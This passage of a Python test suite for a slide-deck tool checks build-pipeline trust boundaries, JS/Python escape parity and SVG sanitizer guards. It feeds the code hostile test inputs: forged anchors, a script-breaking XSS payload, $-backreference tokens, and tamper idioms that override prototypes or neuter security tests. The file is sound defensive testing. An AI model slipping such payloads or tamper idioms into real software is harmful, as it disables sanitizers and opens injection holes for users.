                expanded = json.load(open(expanded_path, encoding="utf-8"))
                rt_types = set()
                for lane in expanded.get("lanes", []):
                    for item in lane.get("items", []):
                        for slide in item.get("slides", []):
                            for block in slide.get("blocks", []):
                                rt_types.add(block.get("type"))
                missing = [bt for bt in NEW_BLOCKS if bt not in rt_types]
                if not missing:
                    ok("Turbo round-trip preserves all 6 new block types")
                else:
                    fail("Turbo round-trip", f"missing: {missing}")
            else:
                fail("turbo expand", r2.stdout + r2.stderr)
        else:
            fail("deck turbo", r.stdout + r.stderr)

        # Validate the test deck
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), deck_path],
                           capture_output=True, text=True)
        if r.returncode == 0:
            ok("Test deck with all new blocks validates")
        else:
            fail("Test deck validation", r.stdout + r.stderr)

    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ━━━ Build-Pipeline Trust Boundary ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

# The class this guards: a build step that rewrites trusted source must never
# run over a buffer that already holds untrusted deck bytes. Deck content can
# forge whatever anchor such a step keys on, re-aiming it at trusted code.
# These tests are deliberately anchor-agnostic — they assert the invariant
# (deck bytes never change template bytes), not any one pattern — so a future
# post-injection transform keyed on some other token fails them too.

DECK_LINE_RE = re.compile(r'(?m)^(?:const STARTUP_PATCH = ).*$')

def _trusted_region(artifact_text):
    """The artifact with the injected deck line collapsed to a sentinel."""
    return DECK_LINE_RE.sub("<<DECK>>", artifact_text)


def _deck_with_payload(payload_blocks):
    return {
        "deckTitle": "Trust Boundary",
        "lanes": [{"title": "Main", "items": [{
            "title": "Item", "status": "todo", "importance": "must",
            "slides": [{
                "title": "Slide", "duration": 60, "bg": "#101010", "color": "#ffffff",
                "blocks": [{"type": "text", "content": c} for c in payload_blocks],
            }],
        }]}],
    }


# Anchors a hostile deck could forge. Each is paired with and without a closing
# token, because the two shapes fail differently: one runs the match off the end
# of the deck into trusted source, the other keeps it inside the deck and drops
# whatever sits between. Both must be inert.
_HOSTILE_PAYLOADS = {
    "changelog-open":   ["const VELA_CHANGELOG = [", "tail"],
    "changelog-closed": ["const VELA_CHANGELOG = [", "vanishes?", "];", "tail"],
    "startup-marker":   ["const STARTUP_PATCH = null;", "tail"],
    "local-mode":       ["const VELA_LOCAL_MODE = false;", "tail"],
    "channel-port":     ["const VELA_CHANNEL_PORT = 0;", "tail"],
    "console-line":     ["console.log('x')", "tail"],
    "comment-line":     ["// dropped?", "tail"],
}

BENIGN_PAYLOAD = ["perfectly ordinary content", "tail"]


def test_build_pipeline_trust_boundary():
    print("\n── Build-Pipeline Trust Boundary ──")

    sys.path.insert(0, SCRIPTS)
    try:
        import assemble as asm
    except Exception as e:  # pragma: no cover
        fail("Import assemble", str(e))
        return

    tmpdir = tempfile.mkdtemp(prefix="vela-trust-")
    try:
        def build(deck, name, minify=True):
            deck_path = os.path.join(tmpdir, name + ".vela")
            out_path = os.path.join(tmpdir, name + ".jsx")
            with open(deck_path, "w", encoding="utf-8") as f:
                json.dump(deck, f)
            asm.assemble(deck_path, out_path, minify=minify)
            with open(out_path, encoding="utf-8") as f:
                return f.read()

        # 1. THE INVARIANT — attacker bytes never change template bytes.
        #    Minify is the path `vela deck ship` always takes, so it is the one
        #    that matters; the plain path is checked too so neither can drift.
        for minify in (True, False):
            label = "minified" if minify else "plain"
            baseline = _trusted_region(build(_deck_with_payload(BENIGN_PAYLOAD),
                                             "benign-" + label, minify))
            for pname, payload in _HOSTILE_PAYLOADS.items():
                got = _trusted_region(build(_deck_with_payload(payload),
                                            f"{pname}-{label}", minify))
                if got == baseline:
                    ok(f"{label}: trusted source unchanged by deck payload '{pname}'")
                else:
                    fail(f"{label}: deck payload '{pname}' altered trusted source",
                         f"{len(baseline)} vs {len(got)} bytes outside the deck line")

        # 2. The deck itself must survive intact — silent content loss is the
        #    quieter half of this bug and leaves valid, wrong output.
        for pname, payload in _HOSTILE_PAYLOADS.items():
            deck = _deck_with_payload(payload)
            art = build(deck, "roundtrip-" + pname)
            m = re.search(r'(?m)^const STARTUP_PATCH = (\{.*\});$', art)
            if not m:
                fail(f"Deck round-trip '{pname}'", "STARTUP_PATCH not found")
                continue
            raw = m.group(1)
            for esc, ch in (("\\u003c", "<"), ("\\u003e", ">"), ("\\u0026", "&")):
                raw = raw.replace(esc, ch)
            try:
                back = json.loads(raw)
            except Exception as e:
                fail(f"Deck round-trip '{pname}'", f"unparseable: {e}")
                continue
            if back == deck:
                ok(f"Deck round-trips byte-exact with payload '{pname}'")
            else:
                fail(f"Deck round-trip '{pname}'", "deck content was altered or dropped")

        # 3. safe_minify's changelog pass must be start-of-line anchored, so it
        #    cannot be re-anchored from inside any single-line value.
        mid_line = 'const X = "const VELA_CHANGELOG = [";\nconst KEEP = 1;\n'
        if asm.safe_minify(mid_line) == mid_line.rstrip("\n"):
            ok("safe_minify: mid-line changelog anchor does not match")
        else:
            fail("safe_minify: mid-line changelog anchor", "pattern matched inside a value")

        real = 'const VELA_CHANGELOG = [\n  { v: "1.0" },\n];\nconst KEEP = 1;\n'
        if "const VELA_CHANGELOG = [];" in asm.safe_minify(real):
            ok("safe_minify: real changelog block still collapsed")
        else:
            fail("safe_minify: real changelog block", "declaration was not collapsed")

        # 4. The fail-closed gate must reject any post-injection mutation.
        tpl = "a\n" + asm.MARKER + "\nb\n"
        inj = "const STARTUP_PATCH = {};"
        good = tpl.replace(asm.MARKER, inj, 1)
        if asm.verify_injection_integrity(good, tpl, inj):
            ok("verify_injection_integrity: accepts a clean assembly")
        else:
            fail("verify_injection_integrity: clean assembly", "rejected a valid build")
        if not asm.verify_injection_integrity(good.replace("b", ""), tpl, inj):
            ok("verify_injection_integrity: rejects a mutated assembly")
        else:
            fail("verify_injection_integrity: mutated assembly", "corruption passed the gate")

        # 5. Same invariant on the local preview server, which builds its HTML
        #    through a separate path with its own transforms.
        try:
            sys.path.insert(0, DEV_SCRIPTS)
            import importlib
            srv_mod = importlib.import_module("serve")

            class _FakeServer:
                channel_port = 0
                ai_enabled = False
                _channel_token = ""
                _vendor_available = False

            prep = srv_mod.VelaLocalServer._prepare_html
            base = _trusted_region(prep(_FakeServer(),
                                        _deck_with_payload(BENIGN_PAYLOAD), "deck"))
            bad = 0
            for pname, payload in _HOSTILE_PAYLOADS.items():
                got = _trusted_region(prep(_FakeServer(),
                                           _deck_with_payload(payload), "deck"))
                if got != base:
                    bad += 1
                    fail(f"serve.py: deck payload '{pname}' altered trusted output")
            if not bad:
                ok("serve.py: trusted shell and app source unchanged by every deck payload")

            # Escaping must still hold after the reorder: proven on the built
            # HTML, not by grepping the source for a helper call.
            html = prep(_FakeServer(),
                        _deck_with_payload(["</script><img src=x>", "&amp;"]), "deck")
            line = next((l for l in html.split("\n")
                         if l.startswith("const STARTUP_PATCH = ")), "")
            if line and "<" not in line and ">" not in line and "\\u003c" in line:
                ok("serve.py: deck JSON reaches <script> with HTML tokens escaped")
            else:
                fail("serve.py deck JSON escaping", "raw HTML tokens survived into the script block")
        except Exception as e:
            fail("serve.py trust-boundary check", str(e))
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ━━━ Script-Context Injection Parity (Phase 5) ━━━━━━━━━━━━━━━━━━━

def test_script_context_escape_parity():
    """Phase 5 (script-context injection parity):

    1. The Python helper (assemble.py:escape_for_script_context) and the ONE
       canonical JS implementation (vela-neutralino/resources/js/script-escape.js)
       must escape a hostile payload — <, >, &, $', $`, $&, U+2028, U+2029,
       </script> — identically. The JS file is exercised through BOTH loader
       shapes it supports: Node `require()` (render-offline.js call sites) and
       classic-<script> global attachment with no `module`/`require` in scope
       (the nl-boot.js webview call site).
    2. Every JS call site that splices STARTUP_PATCH into source text
       (nl-boot.js, tools/vela-dev/scripts/render-offline.js, and the sibling
       .hyper-sprint/render-offline.js if present) must use the replacer-
       FUNCTION form of `.replace()` — a plain-string replacement lets deck
       content contain $&/$`/$'-style backreferences that splice adjacent
       template bytes into the injected value.
    """
    print("\n── Script-Context Escape Parity (Phase 5) ──")

    script_escape_js = os.path.join(REPO_ROOT, "vela-neutralino", "resources", "js", "script-escape.js")
    nl_boot_js = os.path.join(REPO_ROOT, "vela-neutralino", "resources", "js", "nl-boot.js")
    render_offline_js = os.path.join(DEV_SCRIPTS, "render-offline.js")
    hyper_sprint_render_offline_js = os.path.join(REPO_ROOT, ".hyper-sprint", "render-offline.js")

    if not os.path.exists(script_escape_js):
        fail("script-escape.js exists", f"missing: {script_escape_js}")
        return

    # Payload deliberately includes every char class the escaper must handle,
    # plus the $-pattern tokens that only the replacer-function form (not the
    # escaper) neutralizes.
    payload = "<>&$'$`$&  </script>"

    sys.path.insert(0, SCRIPTS)
    try:
        from assemble import escape_for_script_context
    except Exception as e:
        fail("Import assemble.escape_for_script_context", str(e))
        return

    py_json = json.dumps(payload, ensure_ascii=False)
    py_escaped = escape_for_script_context(py_json)

    node_probe = r'''
const fs = require("fs");
const vm = require("vm");
const filePath = process.argv[1];
const jsonStr = process.argv[2];

// (a) Node CommonJS require() path — used by render-offline.js.
const { escapeForScriptContext: viaRequire } = require(filePath);

// (b) classic-<script> global-attachment path — used by nl-boot.js. Runs the
// SAME source with no `module`/`require`/`exports` in scope, exactly like a
// plain non-module <script src> tag in index.html.
const src = fs.readFileSync(filePath, "utf8");
const sandbox = {};
vm.createContext(sandbox);
vm.runInContext(src, sandbox);
const viaGlobal = sandbox.escapeForScriptContext;

process.stdout.write(JSON.stringify({
  viaRequire: viaRequire(jsonStr),
  viaGlobal: typeof viaGlobal === "function" ? viaGlobal(jsonStr) : null,
}));
'''
    try:
        r = subprocess.run(
            ["node", "-e", node_probe, "--", script_escape_js, py_json],
            capture_output=True, text=True, timeout=30,
        )
    except FileNotFoundError:
        skip("Script-context escape parity", "node not on PATH")
        return
    except subprocess.TimeoutExpired:
        fail("Script-context escape parity", "node probe timeout after 30s")
        return

    if r.returncode != 0:
        fail("script-escape.js loads under Node (both loader shapes)", r.stdout + r.stderr)
        return

    try:
        js_out = json.loads(r.stdout)
    except Exception as e:
        fail("Parse script-escape.js probe output", f"{e}: {r.stdout!r}")
        return

    if js_out.get("viaRequire") == py_escaped:
        ok("JS require() path == Python escape_for_script_context() (identical on hostile payload)")
    else:
        fail("JS require() path parity", f"py={py_escaped!r} js={js_out.get('viaRequire')!r}")

    if js_out.get("viaGlobal") == py_escaped:
        ok("JS classic-<script> global path == Python escape_for_script_context() (identical on hostile payload)")
    else:
        fail("JS classic-<script> global path parity", f"py={py_escaped!r} js={js_out.get('viaGlobal')!r}")

    # Source-level: every call site must use the replacer-FUNCTION form —
    # `.replace(marker, () => ...)` — not a plain-string replacement.
    replacer_fn_re = re.compile(r"\.replace\(\s*marker\s*,\s*\(\s*\)\s*=>")

    sites = [
        ("nl-boot.js", nl_boot_js),
        ("tools/vela-dev/scripts/render-offline.js", render_offline_js),
    ]
    if os.path.exists(hyper_sprint_render_offline_js):
        sites.append((".hyper-sprint/render-offline.js", hyper_sprint_render_offline_js))
    else:
        skip(".hyper-sprint/render-offline.js replacer-function form", "file not present in this tree")

    for label, filepath in sites:
        if not os.path.exists(filepath):
            fail(f"{label} exists", f"missing: {filepath}")
            continue
        with open(filepath, "r", encoding="utf-8") as f:
            src = f.read()
        if replacer_fn_re.search(src):
            ok(f"{label} uses replacer-function form for STARTUP_PATCH injection")
        else:
            fail(f"{label} replacer-function form",
                 "expected `.replace(marker, () => ...)` — plain-string replacement "
                 "lets deck content splice via $&/$`/$' backreferences")
        # Every call site must delegate to the shared escaper, not a private copy.
        if "escapeForScriptContext(" in src:
            ok(f"{label} calls the shared escapeForScriptContext()")
        else:
            fail(f"{label} shared escaper usage",
                 "expected a call to escapeForScriptContext() instead of an inline escape chain")


def test_svg_style_recurrence_guards():
    """The SVG-<style> UI-integrity recurrence guards (lint + runtime) must be
    load-bearing: reject re-admission / skip-dodge idioms and NOT false-positive on
    clean code. (Round-3/4 adversarial finding: the guards had no self-test.)"""
    print("\n🛡️  SVG-<style> recurrence guards")
    lint = os.path.join(DEV_SCRIPTS, "lint.py")

    def lint_clean(parts_dir):
        r = subprocess.run([sys.executable, lint, "--parts", parts_dir],
                           capture_output=True, text=True, timeout=90)
        return r.returncode == 0

    if lint_clean(PARTS_DIR):
        ok("recurrence guards: real src/parts lints clean (no false positive)")
    else:
        fail("recurrence guards: real src/parts must lint clean")

    # Each idiom is (file, needle_or_None, replacement, label). needle=None => append.
    idioms = [
        ("part-imports.jsx", '  "image",  // href/xlink:href pass scheme allowlist',
         '  "image",  // href/xlink:href pass scheme allowlist\n  "style",', "literal <style> re-admit"),
        ("part-imports.jsx", 'const SVG_URL_REF_ATTRS',
         'const _SAT = SVG_ALLOWED_TAGS;\n_SAT.has = (t) => t === "sty" + "le";\nconst SVG_URL_REF_ATTRS',
         "aliased .has membership override (part-imports)"),
        # Gap A: the tamper can live in ANY part-file (one module scope in the monolith).
        ("part-app.jsx", None,
         '\nconst _XSAT = SVG_ALLOWED_TAGS;\n_XSAT.has = (t) => t === "sty" + "le";\n',
         "cross-part aliased .has override (part-app)"),
        ("part-app.jsx", None,
         '\nSet.prototype.has = function () { return true; };\n', "cross-part Set.prototype patch"),
        ("part-uitest2.jsx", 'cannot restyle/relocate app chrome (S16/S17 redress+clickjack)", fn:',
         'cannot restyle/relocate app chrome (S16/S17 redress+clickjack)", /*fn:*/ requiresAI: true, fn:',
         "requiresAI skip-dodge on flagship security test"),
        # Gap B: a vacuous security-named test (no sanitizeSvgMarkup call) neuters the guard.
        ("part-uitest2.jsx", None,
         '\nconst _bogusSecTest = { name: "SECURITY: bogus <style> vacuous", fn: async () => { return true; } };\n',
         "vacuous security test (no sanitizeSvgMarkup call)"),
        # R6B: a built-in prototype override the sanitizer's tag lookup trusts.
        ("part-app.jsx", None,
         '\nString.prototype.toLowerCase = function () { return "g"; };\n',
         "built-in prototype override (toLowerCase)"),
        ("part-app.jsx", None,
         '\nObject.defineProperty(Element.prototype, "localName", { get() { return "g"; } });\n',
         "defineProperty on Element.prototype (localName getter)"),
        # R6C: tamper in part-pptx.jsx (formerly missing from the scan list).
        ("part-pptx.jsx", None,
         '\nconst _PP = SVG_ALLOWED_TAGS; _PP.has = (t) => t === "style";\n',
         "cross-part tamper in part-pptx.jsx"),
        # R6B: a chrome-safety test that calls the sanitizer but drops its assertion.
        ("part-uitest2.jsx", None,
         '\nconst _neuter = { name: "SECURITY: overlay app chrome bogus", fn: async () => { sanitizeSvgMarkup("<rect/>"); return true; } };\n',
         "neutered chrome-safety test (calls sanitizer, no computed-style assertion)"),
        # R7B/R7C: keeps the required tokens as DEAD code but hardcodes the result.
        ("part-uitest2.jsx", None,
         '\nconst _dead = { name: "SECURITY: overlay app chrome deadcode", fn: async () => { const h = document.createElement("div"); sanitizeSvgMarkup("<rect/>"); getComputedStyle(h); return true; } };\n',
         "dead-code-token neuter (getComputedStyle present but return true)"),
    ]
    # Each idiom lints its own throwaway copy of the parts. The lint runs are
    # independent processes, so they run in a small thread pool; results are
    # still reported in idiom order, one ok/fail per idiom as before.
    def lint_idiom(fname, needle, repl):
        tmp = tempfile.mkdtemp()
        try:
            dst = os.path.join(tmp, "parts")
            shutil.copytree(PARTS_DIR, dst)
            fp = os.path.join(dst, fname)
            with open(fp, encoding="utf-8") as f:
                s = f.read()
            if needle is None:
                mutated = s + repl
            elif needle in s:
                mutated = s.replace(needle, repl, 1)
            else:
                return None  # fixture needle missing
            with open(fp, "w", encoding="utf-8") as f:
                f.write(mutated)
            return lint_clean(dst)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    with ThreadPoolExecutor(max_workers=max(2, min(4, os.cpu_count() or 2))) as pool:
        futures = [pool.submit(lint_idiom, fname, needle, repl) for fname, needle, repl, _label in idioms]
        for (_fname, _needle, _repl, label), fut in zip(idioms, futures):
            clean = fut.result()
            if clean is None:
                fail(f"recurrence guards: fixture needle missing for '{label}'")
            elif not clean:
                ok(f"recurrence guards: lint rejects {label}")
            else:
                fail(f"recurrence guards: lint MUST reject {label}")

    # R7B: a decoy sanitizer (a clean copy — even inside a /* */ comment — so a
    # first-match extraction tests it while the real one re-admits <style>) must make
    # the node sanitizer suite FAIL via its exactly-one-definition check.
    mxss = os.path.join(REPO_ROOT, "tests", "test_svg_mxss.cjs")
    tmp = tempfile.mkdtemp()
    try:
        with open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8") as f:
            s = f.read()
        decoy = "/* decoy\nfunction sanitizeSvgMarkup(raw) { return raw; }\n*/\n"
        fake = os.path.join(tmp, "pi.jsx")
        with open(fake, "w", encoding="utf-8") as f:
            f.write(s.replace("function sanitizeSvgMarkup(raw) {", decoy + "function sanitizeSvgMarkup(raw) {", 1))
        env = os.environ.copy()
        env["NODE_PATH"] = os.pathsep.join(filter(None, [
            env.get("NODE_PATH", ""), os.path.join(REPO_ROOT, "node_modules"), "/tmp/node_modules"]))
        try:
            # Pass the decoy copy as an explicit CLI arg (not an env var) — the real
            # CI-gating invocation elsewhere passes no arg and always reads the real file.
            r = subprocess.run(["node", mxss, fake], capture_output=True, text=True, timeout=60, env=env)
            if r.returncode == 2:
                skip("recurrence guards: node decoy check", "jsdom not installed")
            elif r.returncode != 0:
                ok("recurrence guards: node sanitizer suite rejects a decoy sanitizer definition")
            else:
                fail("recurrence guards: node suite MUST reject a decoy sanitizer (exactly-one check)")
        except (FileNotFoundError, subprocess.TimeoutExpired):
            skip("recurrence guards: node decoy check", "node unavailable")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    # Runtime / value pieces the lint can't behaviourally test — assert present in source.
    with open(os.path.join(PARTS_DIR, "part-uitest.jsx"), encoding="utf-8") as f:
        ut = f.read()
    if "security test must not be requiresAI-skippable" in ut:
        ok("recurrence guards: runner fails a requiresAI-skipped security test at runtime")
    else:
        fail("recurrence guards: runner must fail a requiresAI-skipped security test")
    with open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8") as f:
        pi = f.read()
    if "position|top|left|right|bottom|inset" in pi and "pointer-events" in pi:
        ok("recurrence guards: SVG inline-style layout/position denylist present")
    else:
        fail("recurrence guards: SVG inline-style layout/position denylist missing")


if __name__ == "__main__":
    args = sys.argv[1:]
    run_all = "--all" in args
    run_unit = "--unit" in args or (not args) or run_all
    run_integration = "--integration" in args or (not args) or run_all

    print("⛵ Vela Slides Test Suite\n")

    if run_unit:
        prefetch_node_suites()
        test_unit()
        test_security()
        test_css_color_exfil()
        test_audit_2025_05_fixes()
        test_known_bugs()
        test_editor_ux_bugs()
        test_slide_editor_ux_features()
        test_toc_nav_and_gallery_titlecards()
        test_product_tour()
        test_ip_hygiene()
        test_v10_features()
        test_channel_local()
        test_server_hardening()
        test_block_primitives()
        test_checklist_label_roundtrip()
        test_study_notes()
        test_slide_numeric_fields()
        test_deck_session()
        test_deck_theme_validate()
        test_story_slide_fields()
        test_bg_gradient_validation()
        test_validate_total_on_hostile_shapes()
        test_deck_key_allowlist_structure()
        test_pdf_title_cards()
        test_review_fix_title_and_shortcuts()
        test_script_context_escape_parity()
        test_build_pipeline_trust_boundary()
        test_svg_style_recurrence_guards()
    if run_integration:
        test_integration()
        test_cli_commands()
        test_serve_auth()

    extra_fails = 0
    if run_all:
        extra_fails += run_server_tests()
        extra_fails += run_concat_sync()
        extra_fails += run_e2e_tests()
        extra_fails += run_pptx_e2e_tests()

    total_fails = fails + (1 if extra_fails else 0)

    print(f"\n{'━' * 40}")
    print(f"  ✅ {passes} passed  {(str(skips) + ' skipped  ') if skips else ''}{'❌ ' + str(fails) + ' failed' if fails else ''}")
    if run_all and extra_fails:
        print(f"  ❌ External test suites had failures")
    print(f"{'━' * 40}")

    sys.exit(1 if total_fails else 0)
